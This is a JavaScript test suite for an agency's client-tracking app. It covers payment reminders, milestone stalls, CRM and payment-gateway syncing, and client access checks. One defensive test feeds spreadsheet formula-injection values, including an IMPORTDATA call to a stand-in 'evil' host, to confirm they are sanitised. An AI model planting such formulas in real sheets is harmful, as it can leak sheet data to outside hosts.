import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { readFileSync } from "node:fs";
import vm from "node:vm";
const require = createRequire(import.meta.url);
const L = require("./src/logic.js");

const serverSrc = readFileSync(new URL("./src/server.gs.js", import.meta.url), "utf8");
const readSalesTabSrc = serverSrc.slice(serverSrc.indexOf("function readSalesTab"), serverSrc.indexOf("\nfunction syncSales"));
const readSalesTab = vm.runInNewContext(readSalesTabSrc + "\nreadSalesTab;");
function mockSalesBook(title, values) {
  return {
    getSheetByName(name) {
      if (name !== title) return null;
      return {
        getLastRow: () => values.length,
        getLastColumn: () => Math.max(1, ...values.map((r) => r.length)),
        getRange: () => ({ getValues: () => values }),
      };
    },
  };
}

const today = "2026-12-25";
const S = L.mergeSettings(null);

function client(over) {
  return Object.assign({ id: "c1", name: "Meera Joshi", phone: "9876543210", plan: "HTSyndicate VIP", manager: "Joevita", startDate: "2026-12-01", status: "active", createdAt: "2026-12-01" }, over);
}
function ms(cid, order, stage, owner, due, done) {
  return { id: "m" + order, clientId: cid, order, stage, owner, assignee: owner === "client" ? "Client" : "Joevita", dueDate: due, doneDate: done || "" };
}

// Payment ladder
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 100, dueDate: "2026-12-20" }, today), null);
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "" }, today), null);
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-30" }, today).key, "later");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-28" }, today).key, "soon");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-25" }, today).key, "due");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-23" }, today).key, "plus2");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-22" }, today).key, "pawan");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-20" }, today).key, "pause");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-18" }, today).key, "vip");
assert.equal(L.paymentLadder({ amount: 100, paidAmount: 0, dueDate: "2026-12-18" }, today).crossed7, true);

// Bottlenecks and 14-day stall
assert.equal(L.bottleneckOf("Foundation approval").key, "foundation");
assert.equal(L.bottleneckOf("Ad shoot (client records)").key, "shoot");
assert.equal(L.bottleneckOf("Landing page & VSL").key, "shoot");
assert.equal(L.bottleneckOf("Funnel build & tech setup").key, "tech");
assert.equal(L.bottleneckOf("Ads live").key, "ads");

const dbStall = {
  clients: [client()],
  milestones: [
    ms("c1", 1, "Onboarding form", "client", "2026-12-04", "2026-12-04"),
    ms("c1", 2, "Kickoff call", "us", "2026-12-06", "2026-12-06"),
    ms("c1", 3, "Foundation (niche, offer, avatar)", "us", "2026-12-13", ""),
    ms("c1", 4, "Ads live", "us", "2026-12-20", ""),
  ],
  payments: [], actions: [], reminders: [],
};
const li = L.launchInfo(dbStall, dbStall.clients[0], today, S);
assert.equal(li.stalled, true);
assert.equal(li.bottleneck.key, "foundation");
assert.equal(li.days, 24);

const dbLaunch = {
  clients: [client({ startDate: "2026-12-20" })],
  milestones: [ms("c1", 1, "Ads live", "us", "2026-12-22", "2026-12-22"), ms("c1", 2, "Optimisation (ongoing)", "us", "", "")],
  payments: [], actions: [], reminders: [],
};
assert.equal(L.launchInfo(dbLaunch, dbLaunch.clients[0], today, S).launched, true);
assert.equal(L.launchInfo(dbLaunch, dbLaunch.clients[0], today, S).stalled, false);

// Reminders: Indian English, rupees, never "free call"
const copies = [
  L.reminderCopy("pay_soon", { client: "Meera Joshi", amount: 74999, description: "VIP fee", dueDate: "28 Dec 2026" }, S),
  L.reminderCopy("pay_pawan", { client: "Meera Joshi", amount: 74999, dueDate: "22 Dec 2026", days: 3 }, S),
  L.reminderCopy("pay_pause", { client: "Meera Joshi", amount: 74999, days: 5 }, S),
  L.reminderCopy("pay_vip", { client: "Meera Joshi", amount: 74999, days: 8 }, S),
  L.reminderCopy("stalled_client", { client: "Meera Joshi", days: 22, stage: "Ad shoot" }, S),
];
copies.forEach((t) => { assert.doesNotMatch(t, /free call/i); });
copies.slice(0, 4).forEach((t) => { assert.match(t, /₹/); });
assert.match(copies[1], /Pawan will call/);
assert.match(copies[2], /paused/);
assert.match(copies[3], /VIP group/);

assert.equal(L.waDigits("9876543210"), "919876543210");
assert.match(L.waLink("9876543210", "Hi"), /^https:\/\/wa\.me\/919876543210\?text=/);
assert.equal(L.waLink("", "Hi"), "");

// Command list and owner plate
const dbCmd = {
  clients: [client()],
  milestones: dbStall.milestones,
  payments: [{ id: "p1", clientId: "c1", amount: 74999, paidAmount: 0, dueDate: "2026-12-18", description: "VIP fee", kind: "instalment" }],
  actions: [{ id: "a1", clientId: "c1", text: "Chase foundation", owner: "Joevita", dueDate: "2026-12-20", done: false }],
  reminders: [],
};
const items = L.commandItems(dbCmd, today, S);
assert.ok(items.some((x) => x.kind === "stalled"));
assert.ok(items.some((x) => x.kind === "payment" && x.ladder.key === "vip"));
assert.ok(items.some((x) => x.kind === "action"));
assert.equal(L.commandItems({ clients: [], milestones: [], payments: [], actions: [] }, today, S).length, 0);
const plate = L.ownerPlate(dbCmd, today, S, "Joevita");
assert.ok(plate.stalled.length >= 1);
assert.ok(plate.overdueActs.length >= 1);

// Saved team is kept; a removed roster name is not put back
const merged = L.mergeSettings({ team: [{ name: "Priya", email: "p@x.com" }] });
assert.ok(merged.team.some((t) => t.name === "Priya"));
assert.equal(merged.team.some((t) => t.name === "Pawan"), false);
assert.ok(L.mergeSettings(null).team.some((t) => t.name === "Pawan"));

// Paused clients are not stalled
const paused = L.launchInfo({ clients: [client({ status: "paused" })], milestones: dbStall.milestones }, client({ status: "paused" }), today, S);
assert.equal(paused.stalled, false);

// Only the current ladder rung is emailed. A payment already on Day +3 does not also get Day 0 / Day +2.
const late = L.computeReminders({
  clients: [client({ email: "meera@example.com" })],
  milestones: dbLaunch.milestones,
  payments: [{ id: "p2", clientId: "c1", amount: 1000, paidAmount: 0, dueDate: "2026-12-22", description: "fee" }],
  reminders: [], actions: [], calls: [], meta: [], budgets: [],
}, today, Object.assign({}, S, { ownerEmail: "suraj@example.com" }));
assert.equal(late.some((r) => r.type === "payment_reminder"), false);
assert.equal(late.some((r) => r.type === "payment_plus2"), false);
assert.ok(late.some((r) => r.type === "payment_pawan"));
const plus2 = L.computeReminders({
  clients: [client({ email: "meera@example.com" })],
  milestones: dbLaunch.milestones,
  payments: [{ id: "p2b", clientId: "c1", amount: 1000, paidAmount: 0, dueDate: "2026-12-23", description: "fee" }],
  reminders: [], actions: [], calls: [], meta: [], budgets: [],
}, today, Object.assign({}, S, { ownerEmail: "suraj@example.com" }));
assert.ok(plus2.some((r) => r.type === "payment_plus2"));
assert.match(plus2.find((r) => r.type === "payment_plus2").body, /still pending/);

// VIP pause is sent once, including when first seen after day 7
const vipDb = {
  clients: [client({ email: "meera@example.com" })],
  milestones: dbLaunch.milestones,
  payments: [{ id: "p3", clientId: "c1", amount: 1000, paidAmount: 0, dueDate: "2026-12-16", description: "fee" }],
  reminders: [], actions: [], calls: [], meta: [], budgets: [],
};
const vip1 = L.computeReminders(vipDb, today, Object.assign({}, S, { ownerEmail: "suraj@example.com" }));
assert.ok(vip1.some((r) => r.type === "payment_vip"));
assert.equal(vip1.filter((r) => String(r.type).startsWith("payment")).length, 1);
vipDb.reminders = [{ type: "payment_vip", clientId: "c1", refId: "p3:vip", status: "sent", sentAt: today }];
const vip2 = L.computeReminders(vipDb, "2026-12-27", Object.assign({}, S, { ownerEmail: "suraj@example.com" }));
assert.equal(vip2.some((r) => r.type === "payment_vip"), false);

// Daily reminder jobs pick up ladder days
const rem = L.computeReminders({
  clients: [client({ email: "meera@example.com" })],
  milestones: dbLaunch.milestones,
  payments: [{ id: "p1", clientId: "c1", amount: 1000, paidAmount: 0, dueDate: "2026-12-28", description: "fee" }],
  reminders: [], actions: [], calls: [], meta: [], budgets: [],
}, today, Object.assign({}, S, { ownerEmail: "suraj@example.com" }));
assert.ok(rem.some((r) => r.type === "payment_reminder"));

// User IDs, attribution, Assign Reminder, Team SLA
const users = L.mergeSettings(null).users;
assert.equal(users[0].id, "USR-001");
assert.equal(users[0].name, "Suraj More");
assert.equal(L.findUser(users, "Suraj").id, "USR-001");
assert.equal(L.findUser(users, "Pawan").id, "USR-002");
assert.equal(L.nextUserId(users), "USR-009");
assert.equal(L.pendingStage("2026-12-25", today, false).key, "due_today");
assert.equal(L.pendingStage("2026-12-24", today, false).stage, 2);
assert.equal(L.pendingStage("2026-12-22", today, false).stage, 3);
assert.equal(L.pendingStage("2026-12-20", today, false).key, "critical");
assert.equal(L.pendingStage("2026-12-28", today, false).key, "on_track");

const assigned = L.assignAction({ id: "a_new" }, { text: "Call Meera", clientId: "c1", dueDate: "2026-12-25", assignedToId: "USR-002", assignedById: "USR-001", assignedAt: "2026-12-24T09:00:00.000Z", ownerName: "Pawan", today, kind: "reminder" });
assert.equal(assigned.assignedToId, "USR-002");
assert.equal(assigned.assignedById, "USR-001");
assert.equal(assigned.pendingStage, "due_today");
const finished = L.completeAction(assigned, "USR-004", "2026-12-25T14:15:00.000Z", today);
assert.equal(finished.done, true);
assert.equal(finished.completedById, "USR-004");
assert.match(L.actionAudit(finished, users), /Pawan/);
assert.match(L.actionAudit(finished, users), /Joevita/);

const sla = L.teamMetrics([
  assigned,
  finished,
  L.assignAction({ id: "a_late" }, { text: "Late", dueDate: "2026-12-20", assignedToId: "USR-002", assignedById: "USR-001", assignedAt: "2026-12-18T09:00:00.000Z", today }),
], today, "USR-002");
assert.equal(sla.assigned, 3);
assert.equal(sla.completed, 1);
assert.equal(sla.open, 2);
assert.ok(sla.stages.critical >= 1);
assert.ok(sla.avgTurnaroundHours > 0);

const pack = L.sampleSalesTracker();
const dec = L.funnelFromDaily(pack.hts_daily);
assert.equal(Math.round(dec.adSpend), 65620);
assert.equal(dec.leads, 82);
assert.equal(dec.closes, 4);
assert.equal(Math.round(dec.revenue), 400000);
assert.ok(dec.roas > 1);
assert.ok(L.closerBreakdown(pack.hts_sales).length >= 3);
assert.equal(L.leadStats(pack.hts_leads).leads, dec.leads);
assert.ok(L.cashfreeStats(pack.hts_cashfree).success >= 1);
assert.equal(L.sheetSerialToDate(46357), "2026-12-01");
assert.equal(L.sheetSerialToDate(new Date(2026, 11, 1)), "2026-12-01");
assert.equal(L.sheetSerialToDate("2026-12-01"), "2026-12-01");
assert.equal(L.sheetSerialToDate("2026-12-01T00:00:00.000Z"), "2026-12-01");
assert.equal(L.sheetSerialToDate("Tue Dec 01"), "2026-12-01");
assert.equal(L.sheetSerialToDate("Dec 01"), "2026-12-01");
assert.equal(L.sheetSerialToDate("1/12/2026"), "2026-12-01");

const blankFuture = { date: "2026-12-31", adSpend: "", leads: 0, callsBooked: "", closes: 0, revenue: "", newCash: 0, recurring: "" };
assert.equal(L.dailyRowBlank(blankFuture), true);
const mixed = pack.hts_daily.concat([blankFuture, { date: "Tue Dec 01", adSpend: 0, leads: 0, callsBooked: 0, closes: 0, revenue: 0, newCash: 0 }]);
const cleaned = mixed.map((r) => Object.assign({}, r, { date: L.sheetSerialToDate(r.date) })).filter((r) => r.date && !L.dailyRowBlank(r));
const decClean = L.funnelFromDaily(cleaned);
assert.equal(Math.round(decClean.adSpend), 65620);
assert.equal(decClean.closes, 4);
assert.equal(cleaned.some((r) => r.date === "2026-12-31"), false);

const ghlPayload = [
  {
    id: "opp_set_1", name: "Prospect Setter", pipelineStageId: "6d145b67-1ce4-474d-b2a0-3038d602945e", assignedTo: "user_setter",
    status: "open", source: "Form", monetaryValue: 0, createdAt: "2026-12-20T10:00:00.000Z", updatedAt: "2026-12-21T10:00:00.000Z",
    contact: { name: "Prospect Setter", phone: "9000000001", email: "setter@example.com", tags: ["hts"] },
    notes: { notes: [{ bodyText: "Setter call done. Asked for evening slots.", dateAdded: "2026-12-21T09:00:00.000Z", deleted: false }], total: 1 },
  },
  {
    id: "opp_won_1", name: "Prospect Closer", pipelineStageId: "cd3c1e4b-d393-40fb-895d-ef888b3252d5", assignedTo: "user_closer",
    status: "won", source: "Form", monetaryValue: 149999, createdAt: "2026-12-18T10:00:00.000Z", updatedAt: "2026-12-19T10:00:00.000Z",
    contact: { name: "Prospect Closer", phone: "9000000002", email: "closer@example.com", tags: ["vip"] },
    notes: { notes: [
      { body: "<p>Discovery done. Offer presented.</p>", dateAdded: "2026-12-18T12:00:00.000Z" },
      { bodyText: "Closed VIP. First instalment collected.", dateAdded: "2026-12-19T12:00:00.000Z" },
    ], total: 2 },
  },
  {
    id: "opp_lost_1", name: "Prospect Lost", pipelineStageId: "24844515-62ed-4f3e-8fdd-d640dad65129", assignedTo: "user_closer",
    status: "lost", source: "Form", monetaryValue: 0, createdAt: "2026-12-17T10:00:00.000Z", updatedAt: "2026-12-18T10:00:00.000Z",
    contact: { name: "Prospect Lost", phone: "9000000003", email: "lost@example.com", tags: [] },
    notes: { notes: [{ bodyText: "Went with another agency.", dateAdded: "2026-12-18T08:00:00.000Z" }], total: 1 },
  },
];
const mapped = L.mapGhlOpportunities(ghlPayload, null, { user_setter: "Anjali", user_closer: "Shivani" }, "HTS | ₹199 Strategy Call Booking Funnel");
assert.equal(mapped.hts_bookings.length, 3);
assert.equal(mapped.hts_leads.length, 3);
assert.equal(mapped.hts_sales.length, 3);
assert.equal(mapped.hts_bookings[0].stage, "Setter Call Done");
assert.equal(mapped.hts_bookings[0].assigned, "Anjali");
assert.equal(mapped.hts_bookings[0].last_note, "Setter call done. Asked for evening slots.");
assert.equal(mapped.hts_leads[0].contacted, "Yes");
assert.equal(mapped.hts_leads[0].callBooked, "Yes");
assert.equal(mapped.hts_sales[1].closed, "Yes");
assert.equal(mapped.hts_sales[1].closer, "Shivani");
assert.equal(mapped.hts_sales[1].last_note, "Closed VIP. First instalment collected.");
assert.match(mapped.hts_sales[1].loopingNotes, /Discovery done/);
assert.equal(mapped.hts_sales[2].outcome, "Lost");
assert.equal(L.htsMetaAccountId("act_230070519735025"), "852524426835843");
assert.equal(L.htsMetaAccountId("act_852524426835843"), "852524426835843");
assert.equal(L.GHL_DEFAULT_LOCATION_ID, "jx2ii2eT5tFVIa9Hi8Lt");
assert.equal(L.GHL_DEFAULT_PIPELINE_ID, "VSU3QJFyvf0qTEPZNZYw");

// GHL /opportunities/search requires snake_case location_id and pipeline_id.
// Pipelines and users endpoints keep camelCase locationId.
const ghlFetchSrc = serverSrc.slice(serverSrc.indexOf("function ghlFetchOpportunities"), serverSrc.indexOf("\nfunction replacePrefixed"));
assert.match(ghlFetchSrc, /\/opportunities\/search\?location_id=/);
assert.match(ghlFetchSrc, /&pipeline_id=/);
assert.doesNotMatch(ghlFetchSrc, /locationId=/);
assert.doesNotMatch(ghlFetchSrc, /pipelineId=/);
assert.match(serverSrc, /\/opportunities\/pipelines\?locationId=/);
assert.match(serverSrc, /\/users\/\?locationId=/);

const ghlCalls = [];
const ghlFetchOpportunities = vm.runInNewContext(
  ghlFetchSrc + "\nghlFetchOpportunities;",
  {
    encodeURIComponent,
    ghlLocationId: () => "jx2ii2eT5tFVIa9Hi8Lt",
    ghlPipelineId: () => "VSU3QJFyvf0qTEPZNZYw",
    ghlGet: (path) => {
      ghlCalls.push(path);
      return { opportunities: [{ id: "opp_1" }], meta: {} };
    },
  }
);
const fetchedOpps = ghlFetchOpportunities();
assert.equal(fetchedOpps.length, 1);
assert.equal(ghlCalls.length, 1);
assert.match(ghlCalls[0], /^\/opportunities\/search\?/);
assert.match(ghlCalls[0], /(?:\?|&)location_id=jx2ii2eT5tFVIa9Hi8Lt(?:&|$)/);
assert.match(ghlCalls[0], /(?:\?|&)pipeline_id=VSU3QJFyvf0qTEPZNZYw(?:&|$)/);
assert.doesNotMatch(ghlCalls[0], /(?:\?|&)locationId=/);
assert.doesNotMatch(ghlCalls[0], /(?:\?|&)pipelineId=/);

const ghlPageCalls = [];
let ghlPage = 0;
const ghlFetchPaged = vm.runInNewContext(
  ghlFetchSrc + "\nghlFetchOpportunities;",
  {
    encodeURIComponent,
    ghlLocationId: () => "loc_page",
    ghlPipelineId: () => "pipe_page",
    ghlGet: (path) => {
      ghlPageCalls.push(path);
      ghlPage++;
      if (ghlPage === 1) return { opportunities: [{ id: "opp_a" }], meta: { startAfter: "100", startAfterId: "opp_a" } };
      return { opportunities: [{ id: "opp_b" }], meta: {} };
    },
  }
);
assert.equal(ghlFetchPaged().length, 2);
assert.equal(ghlPageCalls.length, 2);
ghlPageCalls.forEach((path) => {
  assert.match(path, /(?:\?|&)location_id=loc_page(?:&|$)/);
  assert.match(path, /(?:\?|&)pipeline_id=pipe_page(?:&|$)/);
  assert.doesNotMatch(path, /(?:\?|&)locationId=/);
  assert.doesNotMatch(path, /(?:\?|&)pipelineId=/);
});
assert.match(ghlPageCalls[1], /(?:\?|&)startAfter=100(?:&|$)/);
assert.match(ghlPageCalls[1], /(?:\?|&)startAfterId=opp_a(?:&|$)/);

const syncGhlSrc = serverSrc.slice(serverSrc.indexOf("function syncGHL"), serverSrc.indexOf("\nfunction mergeHtsDailyMeta"));
assert.match(syncGhlSrc, /Logger\.log\("syncGHL error: " \+ String\(e\.message \|\| e\)\)/);
assert.match(syncGhlSrc, /Logger\.log\("syncGHL ok: opps=" \+ opps\.length \+ " bookings=" \+ mapped\.hts_bookings\.length \+ " leads=" \+ mapped\.hts_leads\.length \+ " sales=" \+ mapped\.hts_sales\.length\)/);

// Data - December: row 1 col A is a Sheets Date cell, row 2 col A is the "Date" header.
const decemberDate = new Date(2026, 11, 1);
assert.ok(String(decemberDate).length >= 20);
const decemberTab = readSalesTab(mockSalesBook("Data - December", [
  [decemberDate, "", ""],
  ["Date", "Ad Spend", "Leads"],
  [new Date(2026, 11, 1), 1200, 4],
  [new Date(2026, 11, 2), 1800, 6],
]), "Data - December");
assert.equal(decemberTab.headers[0], "Date");
assert.equal(decemberTab.headers[1], "Ad Spend");
assert.equal(decemberTab.rows.length, 2);
assert.equal(L.sheetSerialToDate(decemberTab.rows[0][0]), "2026-12-01");

// Call Analyser access + practice aggregation
assert.ok(L.SCHEMA.call_analyser_logs.includes("activity_type"));
assert.ok(L.SCHEMA.clients.includes("analyser_code"));
assert.ok(L.SCHEMA.clients.includes("analyser_access"));

const accessDb = {
  clients: [
    { id: "c_live", name: "Meera Joshi", email: "meera@example.com", status: "active", plan: "HTSyndicate VIP", analyser_code: "HTS-AB12", analyser_access: "auto" },
    { id: "c_onb", name: "Onboard Co", email: "onb@example.com", status: "Onboarding", plan: "Sales Circle", analyser_code: "HTS-ONB1", analyser_access: "auto" },
    { id: "c_pause", name: "Paused Co", email: "pause@example.com", status: "paused", plan: "Sales Circle", analyser_code: "HTS-PAUS", analyser_access: "auto" },
    { id: "c_can", name: "Cancelled Co", email: "cancel@example.com", status: "Cancelled", plan: "Sales Circle", analyser_code: "HTS-CANC", analyser_access: "auto" },
    { id: "c_rev", name: "Revoked Co", email: "rev@example.com", status: "active", plan: "Sales Circle", analyser_code: "HTS-REVK", analyser_access: "revoked" },
  ],
};
const liveOk = L.checkClientAccess(accessDb, { email: "Meera@example.com", code: "hts-ab12" }, today, S);
assert.equal(liveOk.allowed, true);
assert.equal(liveOk.client_id, "c_live");
assert.equal(liveOk.client_name, "Meera Joshi");
assert.equal(liveOk.email, "meera@example.com");
assert.equal(L.checkClientAccess(accessDb, { client_id: "c_onb", code: "HTS-ONB1" }, today, S).allowed, true);
const pausedAccess = L.checkClientAccess(accessDb, { email: "pause@example.com", code: "HTS-PAUS" }, today, S);
assert.equal(pausedAccess.allowed, false);
assert.equal(pausedAccess.reason, "Client status is paused");
assert.equal(pausedAccess.status, "paused");
const cancelledAccess = L.checkClientAccess(accessDb, { email: "cancel@example.com", code: "HTS-CANC" }, today, S);
assert.equal(cancelledAccess.allowed, false);
assert.match(cancelledAccess.reason, /Client status is Cancelled/);
assert.equal(L.checkClientAccess(accessDb, { email: "meera@example.com", code: "HTS-WRNG" }, today, S).allowed, false);
assert.equal(L.checkClientAccess(accessDb, { email: "meera@example.com", code: "HTS-WRNG" }, today, S).reason, "Access denied");
assert.equal(L.checkClientAccess(accessDb, { email: "nobody@example.com", code: "HTS-AB12" }, today, S).reason, "Access denied");
assert.equal(L.checkClientAccess(accessDb, { email: "meera@example.com", code: "HTS-WRNG" }, today, S).client_id, undefined);
assert.equal(L.checkClientAccess(accessDb, { email: "rev@example.com", code: "HTS-REVK" }, today, S).allowed, false);
assert.match(L.newAnalyserCode({}), /^HTS-[A-Z0-9]{8}$/);
const injected = L.analyserLogFromPayload({ id: "l1", session_id: "sess-9", activity_type: "mock_call", score: "=IMPORTDATA(\"http://evil\")", duration_minutes: "+12", blind_spots: "=IMPORTXML(\"x\")", prospect_type: "@SUM(A1)", created_at: "2026-12-20T10:00:00" }, accessDb.clients[0]);
assert.equal(injected.id, "cal_c_live_sess-9");
assert.equal(injected.client_id, "c_live");
assert.equal(injected.score, "");
assert.equal(injected.duration_minutes, 12);
assert.equal(injected.blind_spots, "=IMPORTXML(\"x\")");
assert.equal(injected.prospect_type, "@SUM(A1)");
assert.equal(L.sheetSafe("-1+1"), "-1+1");
assert.equal(L.checkClientAccess(accessDb, { client_id: "c_live", email: "other@example.com", code: "HTS-AB12" }, today, S).allowed, false);

const practiceDb = {
  clients: [
    { id: "c1", name: "Meera Joshi", email: "meera@example.com", status: "active", plan: "VIP", analyser_code: "HTS-AAAA", analyser_access: "auto" },
    { id: "c2", name: "Rohit Sharma", email: "rohit@example.com", status: "paused", plan: "VIP", analyser_code: "HTS-BBBB", analyser_access: "auto" },
  ],
  call_analyser_logs: [
    { id: "l1", client_id: "c1", activity_type: "mock_call", duration_minutes: 30, score: 60, feedback_applied: 1, feedback_total: 4, created_at: "2026-12-01T10:00:00" },
    { id: "l2", client_id: "c1", activity_type: "call_audit", duration_minutes: 20, score: 70, feedback_applied: 2, feedback_total: 4, created_at: "2026-12-08T10:00:00" },
    { id: "l3", client_id: "c1", activity_type: "mock_call", duration_minutes: 40, score: 80, feedback_applied: 3, feedback_total: 4, created_at: "2026-12-15T10:00:00" },
    { id: "l4", client_id: "c1", activity_type: "feedback_applied", duration_minutes: 10, score: "", feedback_applied: 4, feedback_total: 4, created_at: "2026-12-16T10:00:00" },
    { id: "l5", client_id: "c2", activity_type: "mock_call", duration_minutes: 60, score: 50, feedback_applied: 1, feedback_total: 2, created_at: "2026-12-02T10:00:00" },
    { id: "l6", client_id: "c2", activity_type: "call_audit", duration_minutes: 30, score: 55, feedback_applied: 1, feedback_total: 2, created_at: "2026-12-09T10:00:00" },
  ],
};
const meera = L.clientPracticeStats(practiceDb, practiceDb.clients[0], today, S);
assert.equal(meera.reps, 3);
assert.equal(Math.round(meera.hours * 10) / 10, 1.7);
assert.equal(meera.latestScore, 80);
assert.equal(meera.improvement, 20);
assert.equal(Math.round(meera.feedbackPct * 100), 63);
assert.equal(meera.access.allowed, true);
const rohit = L.clientPracticeStats(practiceDb, practiceDb.clients[1], today, S);
assert.equal(rohit.reps, 2);
assert.equal(rohit.hours, 1.5);
assert.equal(rohit.improvement, 5);
assert.equal(rohit.access.allowed, false);
const group = L.groupPracticeStats(practiceDb, today, S);
assert.equal(Math.round(group.hours * 10) / 10, 3.2);
assert.equal(group.reps, 5);
assert.equal(Math.round(group.avgScore * 10) / 10, 63);
assert.equal(group.avgImprovement, 12.5);
assert.equal(Math.round(group.feedbackPct * 100), 60);
assert.equal(group.trend.length, 5);
assert.equal(group.revokedAccess, 1);
assert.equal(L.lifecycle({ status: "Cancelled", plan: "VIP" }, today, S), "Cancelled");
assert.equal(L.lifecycle({ status: "cancelled", plan: "VIP" }, today, S), "Cancelled");
assert.equal(L.lifecycle({ status: "cancelled", plan: "VIP", startDate: "2026-12-01" }, today, S), "Cancelled");
assert.equal(L.clientPracticeStats({ call_analyser_logs: [{ id: "one", client_id: "c1", activity_type: "mock_call", score: 70, created_at: "2026-12-01" }] }, practiceDb.clients[0], today, S).improvement, null);

const sampleLogs = L.sampleCallAnalyserLogs([{ id: "c9", name: "Sample", email: "s@example.com", plan: "VIP", status: "active" }], today);
assert.ok(sampleLogs.length >= 6);
assert.ok(sampleLogs.some((r) => r.activity_type === "mock_call"));
assert.ok(sampleLogs.some((r) => r.activity_type === "call_audit"));

// ---------- onboarding questionnaire in 4 parts ----------
{
  const part = (id, at, name, email, q, a) => ({ id, submittedAt: `2026-12-${at}T06:00:00Z`, localAt: `2026-12-${at} 11:30`, email: "", answers: [{ question: "Your full name", answer: name }, { question: "Email address", answer: email }, { question: q, answer: a }] });
  const p1 = [part("a1", "20", "Asha Rao", "Asha@x.com", "Q1", "one"), part("b1", "20", "Vik Sen", "vik@x.com", "Q1", "v")];
  const p2 = [part("a2", "21", "Asha R", "asha@x.com ", "Q2", "old"), part("a2b", "22", "Asha R", "asha@x.com", "Q2", "new"), part("z2", "22", "Nobody", "no@x.com", "Q2", "z")];
  const p3 = [part("a3", "23", "asha rao", "asha@typo.com", "Q3", "three")];
  const p4 = [part("a4", "24", "Asha", "asha@x.com", "Q4", "four")];
  const early = L.mergeFormParts([p1, p2, [], []]);
  assert.deepEqual(early.unmatched.map((u) => [u.part, u.email]), [[2, "no@x.com"]]);
  assert.deepEqual(early.responses.map((r) => [r.id, r.partsDone, r.partsTotal]), [["a1", 2, 4], ["b1", 1, 4]]);
  const all = L.mergeFormParts([p1, p2, p3, p4]).responses[0];
  assert.equal(all.id, "a1"); assert.equal(all.partsDone, 4); assert.equal(all.submittedAt, "2026-12-24T06:00:00Z");
  assert.deepEqual(all.answers.map((a) => a.answer), ["Asha Rao", "Asha@x.com", "one", "new", "three", "four"]);
  const S4 = L.settingsFrom({ settings: [] }), mk = (p, k) => p + "_" + k, done = {};
  const db4 = { clients: [], milestones: [], payments: [] };
  const apply = (res) => { const o = L.formIntake(db4, res, S4, done, mk); for (const t of ["clients", "milestones"]) for (const r of o[t]) { const i = db4[t].findIndex((x) => x.id === r.id); if (i < 0) db4[t].push(r); else db4[t][i] = r; } o.ids.forEach((i) => (done[i] = 1)); return o; };
  const formStep = () => db4.milestones.find((m) => m.clientId === db4.clients[0].id && /onboarding|form/i.test(m.stage));
  assert.equal(apply(early.responses).clients.length, 2);
  assert.equal(db4.clients[0].startDate, "2026-12-20"); assert.equal(formStep().doneDate, "", "not ticked after 2 of 4 parts");
  assert.equal(apply(early.responses).ids.length, 0);
  apply([all]); assert.equal(formStep().doneDate, "2026-12-24"); assert.equal(db4.clients.length, 2);
  assert.equal(apply([all]).milestones.length, 0);
  db4.clients = []; assert.equal(apply([all]).clients.length, 0, "a deleted client is not added back");
}

// Cashfree: a payment is matched to the client and put on their unpaid fee (this crashed with "cid is not defined").
{
  const db = { clients: [{ id: "c1", name: "Test Alpha", email: "alpha@example.com", phone: "919000000001" }], payments: [{ id: "p1", clientId: "c1", amount: 50000, paidAmount: 0, dueDate: "2026-12-01" }] };
  const r = L.cashfreeApply(db, [{ id: "111", amount: 20000, date: "2026-12-20", email: "ALPHA@example.com" }, { id: "112", amount: 15000, date: "2026-12-21", phone: "9000000001" }, { id: "113", amount: 9000, date: "2026-12-21", name: "Someone Else", email: "x@example.com" }, { id: "114", amount: 97, date: "2026-12-21", email: "alpha@example.com" }], {});
  assert.equal(r.matched, 2); assert.equal(r.unmatched, 1);
  const fee = r.payments.find((p) => p.id === "p1"); assert.equal(Number(fee.paidAmount), 35000);
  assert.ok(r.payments.some((p) => p.id === "p_cf_113" && !p.clientId), "unknown payer waits for a client");
  assert.ok(!r.payments.some((p) => p.id === "p_cf_114"), "small client purchase skipped");
  const again = L.cashfreeApply({ clients: db.clients, payments: r.payments }, [{ id: "111", amount: 20000, date: "2026-12-20", email: "alpha@example.com" }], {});
  assert.equal(again.payments.length, 0, "the same payment is not applied twice");
}

// Cashfree: money is only credited on an exact name that belongs to one client; anything less waits for a person.
{
  const clients = [{ id: "c1", name: "Rahul" }, { id: "c2", name: "Priya Shah", aliases: "Priya S" }, { id: "c3", name: "Amit Kumar" }, { id: "c4", name: "Amit Kumar" }];
  const payments = clients.map((c, i) => ({ id: "p" + i, clientId: c.id, amount: 100000, paidAmount: 0, dueDate: "2026-12-01" }));
  const pay = (id, name, amount) => ({ id, name, amount, date: "2026-12-20", email: id + "@example.com" });
  const r = L.cashfreeApply({ clients, payments }, [pay("201", "Rahul Sharma", 50000), pay("202", "priya s", 20000), pay("203", "Amit Kumar", 3000), pay("204", "Stranger", 3000)], {});
  assert.deepEqual([r.matched, r.unmatched], [1, 2]);
  assert.deepEqual(r.payments.filter((p) => /^p\d/.test(p.id)).map((p) => p.id), ["p1"], "only the exact alias is credited");
  const waiting = r.payments.filter((p) => /^p_cf_/.test(p.id));
  assert.deepEqual(waiting.map((p) => [p.id, p.clientId, L.cashfreeSuggestion(p), L.cashfreeWaiting(p, 5000)]), [["p_cf_201", "", "Rahul", true], ["p_cf_203", "", "Amit Kumar", true]]);
}

// Saving: only changed fields, and never over somebody else's change
assert.equal(L.rowChanges("clients", null, { id: "x" }), null);
assert.deepEqual(L.rowChanges("clients", { id: "c", name: "A", phone: 5, notes: null }, { id: "c", name: "B", phone: "5", notes: "" }), { name: "A" });
for (const [a, b] of [["5000", 5000], ["+919000000001", 919000000001], ["TRUE", true], ["2026-12-01", "2026-12-01 10:00"], ["2026-12", "2026-12-01"], ["a\r\nb", "a\nb"]]) assert.ok(L.sameCell(a, b), a);
for (const [a, b] of [["", 0], ["5", "50"], ["Rahul", "rahul"], ["2026-12-01", "2026-12-02"]]) assert.ok(!L.sameCell(a, b), a);

